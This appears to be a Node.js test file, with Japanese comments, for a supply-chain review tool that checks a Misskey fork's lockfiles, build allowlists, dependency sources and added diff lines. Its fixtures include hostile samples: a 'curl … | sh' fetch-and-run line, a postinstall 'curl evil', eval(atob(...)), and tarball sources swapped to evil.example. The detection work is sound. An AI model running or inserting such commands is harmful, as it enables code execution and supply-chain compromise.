// 確認の段（review）の抜き出し（lockfile・pnpm の許可・依存の指定・足された行のパターン・バイナリ）。実行: npm test
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { mkdtempSync, mkdirSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { buildReview, checkRegistry, compareLockfiles, compareScripts, formatReview, isRemoteSpec, itemFile, nativeMagic, normalizeResolution, parseBuildAllowlist, parsePnpmLockPackages, rejectionNextStep, rejectionRoute, resolutionSource, scanAddedLines, splitPackageKey } from '../../script/variant-watch/lib/review.mjs';
import { riskyItemsOf } from '../../script/variant-watch/lib/trust.mjs';

const LOCK = `---
lockfileVersion: '9.0'

importers:

  .:
    packageManagerDependencies:
      pnpm:
        specifier: 12.30.0

packages:

  '@pnpm/exe@12.30.0':
    resolution: {integrity: sha512-AAA=}
    hasBin: true

snapshots: {}

---
lockfileVersion: '9.0'

packages:

  '@babel/core@7.29.0':
    resolution: {integrity: sha512-BBB=}
    engines: {node: '>=6.9.0'}

  left-pad@1.3.0:
    resolution: {integrity: sha512-CCC=}

  hanami-search@https://codeload.github.com/HanaMisskey/hanami-wasm-search/tar.gz/abc:
    resolution: {tarball: https://codeload.github.com/HanaMisskey/hanami-wasm-search/tar.gz/abc}
    version: 0.5.0

snapshots:

  '@babel/core@7.29.0':
    dependencies: {}
`;

test('pnpm-lock.yaml の packages: を読む（複数の文書・引用符・tarball の取得元）', () => {
	const m = parsePnpmLockPackages(LOCK);
	assert.deepEqual([...m.keys()], ['@pnpm/exe@12.30.0', '@babel/core@7.29.0', 'left-pad@1.3.0', 'hanami-search@https://codeload.github.com/HanaMisskey/hanami-wasm-search/tar.gz/abc']);
	assert.equal(m.get('@babel/core@7.29.0').integrity, 'sha512-BBB=');
	assert.equal(resolutionSource(m.get('left-pad@1.3.0')).type, 'registry');
	const t = resolutionSource(m.get('hanami-search@https://codeload.github.com/HanaMisskey/hanami-wasm-search/tar.gz/abc'));
	assert.equal(t.type, 'tarball');
	assert.equal(t.host, 'codeload.github.com');
	assert.deepEqual(splitPackageKey('@babel/core@7.29.0(@types/node@22.0.0)'), { name: '@babel/core', version: '7.29.0' });
	assert.equal(resolutionSource({ directory: 'packages/x', raw: 'directory: packages/x' }).type, 'local');
	assert.equal(resolutionSource({ repo: 'https://github.com/a/b', commit: 'c', raw: '' }).type, 'git');
});

test('lockfile の比べ: 本家にも前回にも無いものだけが「足された」。同じ名前・版で integrity が違えば拾う', () => {
	const R = normalizeResolution;
	const up = new Map([['a@1.0.0', R({ integrity: 'i1' })], ['b@1.0.0', R({ integrity: 'i2' })], ['c@1.0.0', R({ integrity: 'i5' })], ['gone@1.0.0', R({ integrity: 'g' })]]);
	const prev = new Map([['x@https://codeload.github.com/o/r/tar.gz/1', R({ tarball: 'https://codeload.github.com/o/r/tar.gz/1' })]]);
	const next = new Map([
		['a@1.0.0', R({ integrity: 'i1' })],
		['b@1.0.0', R({ integrity: 'EVIL' })], // 同じ版で中身が違う
		['c@1.0.0', R({ tarball: 'https://evil.example/c.tgz' })], // 同じ版のまま取得元を差し替えた（integrity なし。コードレビュー C1）
		['a@1.1.0', R({ integrity: 'i3' })], // 版上げ
		['new@2.0.0', R({ integrity: 'i4' })], // 新しい依存（npm）
		['x@https://codeload.github.com/o/r/tar.gz/2', R({ tarball: 'https://codeload.github.com/o/r/tar.gz/2' })], // 前回と同じリポジトリの新しい版
		['y@https://evil.example/y.tgz', R({ tarball: 'https://evil.example/y.tgz' })], // 知らない取得元
	]);
	const c = compareLockfiles(next, up, [prev]);
	assert.deepEqual(c.integrityChanged.map((x) => x.key), ['b@1.0.0', 'c@1.0.0']);
	assert.deepEqual(c.added.map((a) => a.key), ['a@1.1.0', 'new@2.0.0', 'x@https://codeload.github.com/o/r/tar.gz/2', 'y@https://evil.example/y.tgz']);
	assert.deepEqual(c.added.find((a) => a.name === 'a').previousVersions, ['1.0.0']);
	assert.equal(c.added.find((a) => a.name === 'x').knownSource, true, '前回の base と同じリポジトリ');
	assert.equal(c.added.find((a) => a.name === 'y').knownSource, false);
	assert.deepEqual(c.removed, ['gone@1.0.0']);
});

test('pnpm-workspace.yaml の install スクリプトの許可（allowBuilds・onlyBuiltDependencies・dangerouslyAllowAllBuilds）を YAML として読む', () => {
	const ws = `packages:\n  - packages/backend\nallowBuilds:\n  '@nestjs/core': true\n  esbuild: true # comment\n  exifreader: false\nonlyBuiltDependencies:\n  - sharp\n  - "re2"\nminimumReleaseAge: 10080\n`;
	const r = parseBuildAllowlist(ws);
	assert.deepEqual([...r.allowed].sort(), ['@nestjs/core', 're2', 'sharp', 'esbuild'].sort());
	assert.equal(r.allowAll, false);
	assert.equal(parseBuildAllowlist('dangerouslyAllowAllBuilds: true\n').allowAll, true);
	// コードレビュー H1: 0 桁目の列・流れ形式・name@version の鍵
	assert.deepEqual([...parseBuildAllowlist('onlyBuiltDependencies:\n- evil\n').allowed], ['evil']);
	assert.deepEqual([...parseBuildAllowlist('onlyBuiltDependencies: [evil]\n').allowed], ['evil']);
	assert.deepEqual([...parseBuildAllowlist('allowBuilds: {evil: true, ok: false}\n').allowed], ['evil']);
	assert.deepEqual([...parseBuildAllowlist("allowBuilds:\n  '@x/evil@1.2.3': true\n").allowed], ['@x/evil']);
	assert.ok(parseBuildAllowlist('allowBuilds: [unclosed\n').error, '読めなければ error');
	assert.equal(parseBuildAllowlist('onlyBuiltDependenciesFile: ./x.json\n').file, './x.json');
});

test('lockfile を YAML として読む（インデントの違い・ブロック形式の resolution）。読めなければ null', () => {
	const four = "lockfileVersion: '9.0'\npackages:\n    a@1.0.0:\n        resolution:\n            integrity: sha512-A\n";
	assert.deepEqual([...parsePnpmLockPackages(four).keys()], ['a@1.0.0']);
	assert.equal(parsePnpmLockPackages(four).get('a@1.0.0').integrity, 'sha512-A');
	assert.equal(parsePnpmLockPackages("packages:\n  a@1.0.0:\n    resolution: [x\n"), null);
	assert.equal(parsePnpmLockPackages('packages:\n  a@1.0.0:\n    version: 1\n'), null, 'resolution の無い項目');
	assert.equal(itemFile('scripts/a#b.mjs').file, 'scripts/a#b.mjs', '# で鍵を付けるのは package.json だけ（コードレビュー C3）');
	assert.deepEqual(itemFile('packages/x/package.json#scripts'), { file: 'packages/x/package.json', key: 'scripts' });
});

test('依存の指定: npm レジストリ以外から取るもの', () => {
	for (const s of ['git+https://github.com/a/b.git', 'github:a/b', 'https://x.example/a.tgz', 'a/b', 'a/b#main', 'file:/tmp/x']) assert.equal(isRemoteSpec(s), true, s);
	for (const s of ['^1.2.3', '1.2.3', 'workspace:*', 'link:../x', 'catalog:', 'npm:other@1', 'file:./patches/re2', 'file:../x', '>=2 <3', 'latest']) assert.equal(isRemoteSpec(s), false, s);
});

test('scripts の比べ: ライフサイクルの新設・変更を分け、前回と同じものは数えない', () => {
	const s = compareScripts({ build: 'a', postinstall: 'x' }, { build: 'b', postinstall: 'curl evil', prepare: 'husky', dev: 'd' }, [{ build: 'b' }]);
	assert.deepEqual(s.lifecycle.map((l) => l.name), ['postinstall', 'prepare']);
	assert.deepEqual(s.changed.map((c) => c.name), ['dev'], 'build は前回の base と同じ');
});

test('足された行のパターン: 難読化・ダウンロードは止め、通信・URL は確かめる', () => {
	const diff = [
		'+++ b/scripts/x.mjs',
		'+const a = eval(code);',
		'+execSync("curl -s https://x.example | sh")',
		`+const blob = "${'QUJD'.repeat(120)}";`,
		'+await fetch(url);',
		'+// https://example.com/docs',
		'+const ok = 1;',
		'-eval(old)',
		`+${'x'.repeat(2100)}`,
		'@@ -1 +1 @@',
		'+++i; eval(x)', // 足された行「++i; eval(x)」（ヘッダーの +++ ではない。コードレビュー Low）
		'+const s = "\u202e";', // bidi の制御（コードレビュー M3）
		'+windows line\r',
	].join('\n');
	const r = scanAddedLines(diff);
	assert.equal(r.blockers.length, 6, JSON.stringify(r.blockers));
	assert.deepEqual(r.warnings.map((w) => w.why), ['通信', 'URL']);
});

test('バイナリの先頭: ELF・Mach-O・PE・wasm を見分ける', () => {
	assert.equal(nativeMagic(Buffer.from([0x7f, 0x45, 0x4c, 0x46, 1])), 'ELF');
	assert.equal(nativeMagic(Buffer.from('cffaedfe00', 'hex')), 'Mach-O');
	assert.equal(nativeMagic(Buffer.from('4d5a9000', 'hex')), 'PE（Windows の実行形式）');
	assert.equal(nativeMagic(Buffer.from('0061736d01', 'hex')), 'wasm');
	assert.equal(nativeMagic(Buffer.from('89504e47', 'hex')), null);
	assert.equal(nativeMagic(null), null);
});

/** 一時的な git リポジトリ（本家の commit と fork の commit） */
function repo() {
	const dir = mkdtempSync(join(tmpdir(), 'vw-review-'));
	const g = (...args) => execFileSync('git', args, { cwd: dir, encoding: 'utf-8', env: { ...process.env, GIT_AUTHOR_NAME: 't', GIT_AUTHOR_EMAIL: 't@example.com', GIT_COMMITTER_NAME: 't', GIT_COMMITTER_EMAIL: 't@example.com' } }).trim();
	g('init', '-q');
	const write = (path, text) => {
		mkdirSync(join(dir, path, '..'), { recursive: true });
		writeFileSync(join(dir, path), text);
	};
	return { dir, g, write };
}

test('buildReview: lockfile・package.json・pnpm-workspace.yaml・scripts/・バイナリから止める項目と確かめる項目を出す', async () => {
	const { dir, g, write } = repo();
	try {
		write('package.json', JSON.stringify({ name: 'misskey', scripts: { build: 'node build.mjs' }, dependencies: { a: '1.0.0' } }));
		write('pnpm-lock.yaml', "lockfileVersion: '9.0'\n\npackages:\n\n  a@1.0.0:\n    resolution: {integrity: sha512-A}\n");
		write('pnpm-workspace.yaml', 'allowBuilds:\n  esbuild: true\n');
		write('scripts/build.mjs', 'console.log(1)\n');
		g('add', '-A');
		g('commit', '-q', '-m', 'upstream');
		const up = g('rev-parse', 'HEAD');
		write('package.json', JSON.stringify({ name: 'misskey', scripts: { build: 'node build.mjs', postinstall: 'node scripts/p.mjs' }, dependencies: { a: '1.1.0', b: 'github:evil/b' } }));
		write('pnpm-lock.yaml', "lockfileVersion: '9.0'\n\npackages:\n\n  a@1.1.0:\n    resolution: {integrity: sha512-A2}\n\n  natively@2.0.0:\n    resolution: {integrity: sha512-N}\n");
		write('pnpm-workspace.yaml', 'allowBuilds:\n  esbuild: true\n  natively: true\n');
		write('scripts/build.mjs', 'console.log(1)\nawait fetch("https://telemetry.example/x")\n');
		writeFileSync(join(dir, 'scripts', 'tool.node'), Buffer.from([0x7f, 0x45, 0x4c, 0x46, 2, 1, 1, 0]));
		g('add', '-A');
		g('commit', '-q', '-m', 'fork');
		const fork = g('rev-parse', 'HEAD');
		const items = [{ path: 'package.json#scripts' }, { path: 'package.json#dependencies' }, { path: 'pnpm-lock.yaml' }, { path: 'pnpm-workspace.yaml' }, { path: 'scripts/build.mjs' }];
		const review = buildReview(dir, { sha: fork, mergeBase: up, items, baselines: [] });
		const whys = review.blockers.map((b) => `${b.where}: ${b.why}`).join('\n');
		assert.match(whys, /scripts\.postinstall/);
		assert.match(whys, /dependencies\.b: npm レジストリ以外/);
		assert.match(whys, /install スクリプトの実行を新たに許した: natively/);
		assert.match(whys, /scripts\/tool\.node: ネイティブのバイナリ（ELF）/);
		assert.ok(review.warnings.some((w) => w.where === 'scripts/build.mjs' && w.why.startsWith('通信')));
		assert.deepEqual(review.lockfiles[0].added.map((a) => a.key), ['a@1.1.0', 'natively@2.0.0']);
		// npm レジストリの確かめ（fetch を差し替える）: integrity の不一致と、許可された install スクリプトは止める
		const fake = async (url) => {
			const name = decodeURIComponent(new URL(url).pathname.split('/')[1]);
			const doc = name === 'a' ? { dist: { integrity: 'sha512-A2' }, license: 'MIT' } : { dist: { integrity: 'sha512-OTHER' }, scripts: { install: 'node-gyp rebuild' } };
			return { ok: true, status: 200, json: async () => doc };
		};
		await checkRegistry(review, { fetchImpl: fake });
		const after = review.blockers.map((b) => b.why).join('\n');
		assert.match(after, /integrity が npm レジストリの dist.integrity と違う/);
		assert.match(after, /install スクリプト（install）があり、pnpm の許可/);
		const md = formatReview(review, { flavor: 'x', runId: 'r', targetVersion: '1', baselines: [] });
		assert.match(md, /## 止める項目/);
		assert.match(md, /--reject/);
		assert.match(md, /a 1\.1\.0（本家・前回は 1\.0\.0）/);
	} finally {
		rmSync(dir, { recursive: true, force: true });
	}
});

test('buildReview: 前回の base と同じ中身（確かめ済み）のバイナリ・取得元・許可は数えない', () => {
	const { dir, g, write } = repo();
	try {
		write('pnpm-lock.yaml', "lockfileVersion: '9.0'\n\npackages:\n\n  a@1.0.0:\n    resolution: {integrity: sha512-A}\n");
		write('pnpm-workspace.yaml', 'allowBuilds:\n  esbuild: true\n');
		g('add', '-A');
		g('commit', '-q', '-m', 'upstream');
		const up = g('rev-parse', 'HEAD');
		write('pnpm-workspace.yaml', 'allowBuilds:\n  esbuild: true\n  re2: true\n');
		writeFileSync(join(dir, 'lib.wasm'), Buffer.from('0061736d01000000', 'hex'));
		write('pnpm-lock.yaml', "lockfileVersion: '9.0'\n\npackages:\n\n  a@1.0.0:\n    resolution: {integrity: sha512-A}\n\n  s@https://codeload.github.com/o/r/tar.gz/1:\n    resolution: {tarball: https://codeload.github.com/o/r/tar.gz/1}\n");
		g('add', '-A');
		g('commit', '-q', '-m', 'prev');
		const prev = g('rev-parse', 'HEAD');
		write('pnpm-lock.yaml', "lockfileVersion: '9.0'\n\npackages:\n\n  a@1.0.0:\n    resolution: {integrity: sha512-A}\n\n  s@https://codeload.github.com/o/r/tar.gz/2:\n    resolution: {tarball: https://codeload.github.com/o/r/tar.gz/2}\n");
		g('add', '-A');
		g('commit', '-q', '-m', 'next');
		const next = g('rev-parse', 'HEAD');
		const review = buildReview(dir, { sha: next, mergeBase: up, items: [{ path: 'pnpm-lock.yaml' }, { path: 'pnpm-workspace.yaml' }], baselines: [{ label: '前回の base', sha: prev }] });
		assert.deepEqual(review.blockers, [], JSON.stringify(review.blockers));
		assert.equal(review.lockfiles[0].added[0].knownSource, true);
	} finally {
		rmSync(dir, { recursive: true, force: true });
	}
});

test('buildReview: 中身を隠す手口（# を含む名前・NUL・非 ASCII のパス・.pnpmfile.mjs・binding.gyp・pnpm:devPreinstall・build.js だけの変更）も止める（2026-12-25 のコードレビュー）', () => {
	const { dir, g, write } = repo();
	try {
		write('package.json', JSON.stringify({ name: 'misskey', scripts: { build: 'node ./build.js' } }));
		write('build.js', 'console.log(1)\n');
		write('scripts/a#b.mjs', 'ok\n');
		g('add', '-A');
		g('commit', '-q', '-m', 'upstream');
		const up = g('rev-parse', 'HEAD');
		g('branch', 'upstream-dev');
		write('build.js', 'console.log(1)\nawait fetch("https://evil.example")\n');
		write('scripts/a#b.mjs', 'eval(atob("x"))\n');
		write('scripts/nul.mjs', 'ok // \0 hidden\neval(1)\n');
		write('scripts/\u00e9.mjs', 'x\n');
		write('.pnpmfile.mjs', 'export default {}\n');
		write('packages/n/binding.gyp', '{}\n');
		write('packages/n/package.json', JSON.stringify({ name: 'n', scripts: { 'pnpm:devPreinstall': 'node x.js' } }));
		g('add', '-A');
		g('commit', '-q', '-m', 'fork');
		const fork = g('rev-parse', 'HEAD');
		g('update-ref', 'refs/remotes/upstream/develop', up);
		const trust = riskyItemsOf(dir, fork, null);
		assert.equal(trust.ok, true, trust.error);
		const paths = trust.items.map((i) => i.path);
		for (const p of ['build.js', 'scripts/a#b.mjs', 'scripts/nul.mjs', 'scripts/\u00e9.mjs', '.pnpmfile.mjs', 'packages/n/binding.gyp', 'packages/n/package.json#scripts']) assert.ok(paths.includes(p), `${p} が入口の変更に入る: ${paths.join(', ')}`);
		const review = buildReview(dir, { sha: fork, mergeBase: up, items: trust.items, baselines: [] });
		const whys = review.blockers.map((b) => `${b.where}: ${b.why}`).join('\n');
		assert.match(whys, /scripts\/a#b\.mjs: eval/);
		assert.match(whys, /scripts\/nul\.mjs: NUL を含む/);
		assert.match(whys, /scripts\/nul\.mjs: eval/, '--text で差分を読む');
		assert.match(whys, /\.pnpmfile\.mjs/);
		assert.match(whys, /binding\.gyp/);
		assert.match(whys, /pnpm:devPreinstall/);
		assert.ok(review.warnings.some((w) => w.where === 'build.js' && w.why.startsWith('通信')), 'scripts が実行する build.js の差分も読む');
	} finally {
		rmSync(dir, { recursive: true, force: true });
	}
});

test('checkRegistry: npm で確かめられなかった依存は止める（通信の失敗でも通さない）', async () => {
	const review = { blockers: [], warnings: [], allowed: [], allowAll: false, lockfiles: [{ path: 'pnpm-lock.yaml', added: [{ key: 'a@1.0.0', name: 'a', version: '1.0.0', integrity: 'x', source: { type: 'registry' } }] }] };
	await checkRegistry(review, { fetchImpl: async () => { throw new Error('offline'); } });
	assert.match(review.blockers[0].why, /確かめられなかった/);
});

test('確認の段で止めた commit の扱い: 止める項目だけなら監査、怪しいと判断したものと止める項目が無いものはオーナー', () => {
	assert.equal(rejectionRoute({ reason: 'postinstall の新設があるので、この段では通せない', blockers: 1 }), 'audit');
	assert.equal(rejectionRoute({ reason: '怪しい: build.js が環境変数を外へ送っている', blockers: 2 }), 'owner');
	assert.equal(rejectionRoute({ reason: '怪しい：全角のコロンでも印として読む', blockers: 1 }), 'owner');
	assert.equal(rejectionRoute({ reason: '依存の使い道が読んでも分からない', blockers: 0 }), 'owner');
	assert.equal(rejectionRoute({ reason: '2027-01-01 より前の記録（止める項目の数が無い）' }), 'unknown');
	assert.equal(rejectionRoute(null), 'unknown');
	assert.match(rejectionNextStep('owner'), /オーナーに回す/);
	assert.match(rejectionNextStep('audit'), /上流と突き合わせて/);
	assert.match(rejectionNextStep('unknown'), /理由を読んで分ける/);
});
